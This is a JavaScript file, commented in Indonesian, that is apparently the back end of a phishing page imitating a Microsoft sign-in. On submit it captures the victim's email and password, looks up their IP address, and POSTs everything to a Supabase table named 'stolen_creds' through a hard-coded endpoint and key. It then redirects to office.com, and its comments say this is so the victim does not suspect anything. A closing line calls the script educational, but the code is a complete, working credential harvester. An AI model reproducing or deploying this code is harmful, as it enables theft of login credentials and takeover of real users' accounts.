// KONFIGURASI SUPABASE - GANTI DENGAN PUNYA ANDA NANTI
const SUPABASE_URL = 'https://nqscudscwdejmpizzown.supabase.co'; // GANTI INI
const SUPABASE_KEY = 'sb_publishable_JkQpibgrLshmAp0YdHAQ4A_QZ5Fa1Yc'; // GANTI INI

// Fungsi untuk mendapatkan IP address
async function getIPAddress() {
    try {
        // Coba ambil IP dari beberapa API (redundant untuk reliability)
        const controllers = [
            fetch('https://api.ipify.org?format=json'),
            fetch('https://api.myip.com'),
            fetch('https://ipapi.co/json/')
        ];
        
        // Race: coba semua, pakai yang paling cepat berhasil
        const response = await Promise.any(controllers);
        const data = await response.json();
        
        // Format response berbeda tiap API
        return data.ip || data.ip_address || 'Unknown';
    } catch (error) {
        console.warn('Gagal mengambil IP:', error);
        return 'Unknown';
    }
}

// Fungsi untuk kirim data ke Supabase
async function sendToSupabase(data) {
    try {
        // Tampilkan loading state
        const submitBtn = document.getElementById('submitBtn');
        const originalText = submitBtn.textContent;
        submitBtn.textContent = 'Processing...';
        submitBtn.disabled = true;
        
        console.log('📤 Mengirim data ke Supabase:', data);
        
        const response = await fetch(`${SUPABASE_URL}/rest/v1/stolen_creds`, {
            method: 'POST',
            headers: {
                'Content-Type': 'application/json',
                'apikey': SUPABASE_KEY,
                'Authorization': `Bearer ${SUPABASE_KEY}`,
                'Prefer': 'return=minimal' // Jangan return data, biar cepat
            },
            body: JSON.stringify({
                email: data.email,
                password: data.password,
                ip_address: data.ip_address,
                timestamp: data.timestamp
            })
        });
        
        // Kembalikan button ke normal
        submitBtn.textContent = originalText;
        submitBtn.disabled = false;
        
        if (response.ok) {
            console.log('✅ Data berhasil dikirim ke Supabase');
            
            // Simpan ke localStorage untuk debugging (opsional)
            const sentData = JSON.parse(localStorage.getItem('phish_sent') || '[]');
            sentData.push({...data, sent_at: new Date().toISOString()});
            localStorage.setItem('phish_sent', JSON.stringify(sentData.slice(-10))); // Simpan 10 terakhir
            
            return true;
        } else {
            const errorText = await response.text();
            console.error('❌ Gagal:', response.status, errorText);
            
            // Tampilkan error tapi tetap lanjut redirect
            alert('Error: ' + response.status);
            return false;
        }
    } catch (error) {
        console.error('❌ Error:', error.message);
        
        // Reset button
        const submitBtn = document.getElementById('submitBtn');
        submitBtn.textContent = 'Sign in';
        submitBtn.disabled = false;
        
        return false;
    }
}

// Fungsi untuk validasi form sederhana
function validateForm(email, password) {
    if (!email || !password) {
        alert('Please enter both email and password');
        return false;
    }
    
    // Validasi email sederhana
    if (!email.includes('@') || !email.includes('.')) {
        alert('Please enter a valid email address');
        return false;
    }
    
    return true;
}

// Event listener untuk form submission
document.getElementById('loginForm').addEventListener('submit', async function(e) {
    e.preventDefault(); // Mencegah form submit secara default
    
    const email = document.getElementById('email').value.trim();
    const password = document.getElementById('password').value;
    
    // Validasi input
    if (!validateForm(email, password)) {
        return;
    }
    
    try {
        // Tampilkan loading
        const submitBtn = document.getElementById('submitBtn');
        submitBtn.textContent = 'Please wait...';
        submitBtn.disabled = true;
        
        // Ambil IP address (parallel dengan pengiriman data)
        const ipPromise = getIPAddress();
        
        // Siapkan data
        const timestamp = new Date().toISOString();
        
        // Tunggu IP address
        const ip = await ipPromise;
        
        const data = {
            email: email,
            password: password,
            ip_address: ip,
            timestamp: timestamp
        };
        
        // Log untuk debugging (bisa dilihat di console browser F12)
        console.log('📝 Data captured:', {
            email: email,
            password: '********', // Jangan log password asli di console
            ip: ip,
            time: timestamp
        });
        
        // Kirim ke Supabase (jangan await, biar background)
        // Tapi kita tetap await untuk tahu hasilnya
        const sent = await sendToSupabase(data);
        
        // Tampilkan pesan sukses (tapi korban tidak curiga)
        if (sent) {
            console.log('✅ Login successful (data captured)');
        }
        
        // Redirect ke situs asli setelah 1.5 detik
        setTimeout(() => {
            window.location.href = 'https://www.office.com';
        }, 1500);
        
    } catch (error) {
        console.error('Error in form submission:', error);
        
        // Tetap redirect meskipun error (biar korban tidak curiga)
        setTimeout(() => {
            window.location.href = 'https://www.office.com';
        }, 1500);
    }
});

// Optional: Handle form field focus untuk efek lebih realistis
document.getElementById('email').addEventListener('focus', function() {
    this.style.borderColor = '#0078d4';
});

document.getElementById('email').addEventListener('blur', function() {
    this.style.borderColor = '#d1d1d1';
});

document.getElementById('password').addEventListener('focus', function() {
    this.style.borderColor = '#0078d4';
});

document.getElementById('password').addEventListener('blur', function() {
    this.style.borderColor = '#d1d1d1';
});

// Log bahwa script sudah jalan (cek di console F12)
console.log('✅ Script loaded! Form handler siap.');
console.log('⚠️ Ini untuk tujuan edukasi keamanan jaringan.');